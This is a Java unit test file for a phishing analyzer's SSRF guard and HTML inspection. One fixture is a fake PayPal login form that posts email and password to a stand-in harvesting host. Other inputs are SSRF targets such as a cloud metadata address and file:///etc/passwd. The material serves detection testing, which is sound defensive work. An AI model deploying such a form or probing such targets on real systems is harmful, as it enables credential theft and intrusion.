package com.phishguard.analyzer;

import com.phishguard.util.SsrfGuard;
import java.net.URI;
import java.util.ArrayList;
import java.util.List;
import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.*;

class SafeWebContentAnalyzerTest {

    private final SafeWebContentAnalyzer analyzer = new SafeWebContentAnalyzer();

    @Test
    void testSsrfProtectionBlocksInternalAndInvalidSchemes() {
        assertTrue(SsrfGuard.isRestrictedHostOrIp("localhost"));
        assertTrue(SsrfGuard.isRestrictedHostOrIp("127.0.0.1"));
        assertTrue(SsrfGuard.isRestrictedHostOrIp("169.254.169.254"));
        assertTrue(SsrfGuard.isRestrictedHostOrIp("10.0.0.5"));
        assertTrue(SsrfGuard.isRestrictedHostOrIp("192.168.1.1"));
        assertFalse(SsrfGuard.isAllowedHttpUri(URI.create("file:///etc/passwd")));

        var res = analyzer.analyzeSafe("http://127.0.0.1:8080/admin");
        assertTrue(res.ssrfBlocked());
        assertTrue(res.warnings().stream().anyMatch(w -> w.contains("SSRF blocked")));
    }

    @Test
    void testStaticHtmlExtractionFormsBrandMismatchAndHashes() {
        String html = """
            <html>
              <head><title>PayPal Security Verification</title></head>
              <body>
                <h1>Verify your account</h1>
                <form action="https://evil-harvester.example/collect" method="post">
                  <input type="text" name="email" />
                  <input type="password" name="pwd" />
                </form>
              </body>
            </html>
            """;

        var result = analyzer.analyzeHtml(html, "https://not-paypal.example/login", 1,
            List.of("https://not-paypal.example/login"), new ArrayList<>());

        assertEquals("PayPal Security Verification", result.pageTitle());
        assertEquals(1, result.formCount());
        assertEquals(1, result.passwordFieldCount());
        assertTrue(result.hasPasswordFields());
        assertTrue(result.hasExternalFormActions());
        assertTrue(result.externalFormDestinations().contains("evil-harvester.example"));
        assertTrue(result.suspiciousContentKeywords().contains("verify your account"));
        assertFalse(result.normalizedTextHash().isBlank());
        assertFalse(result.domStructureHash().isBlank());
        assertTrue(result.warnings().stream().anyMatch(w -> w.contains("Brand mismatch")));
    }
}
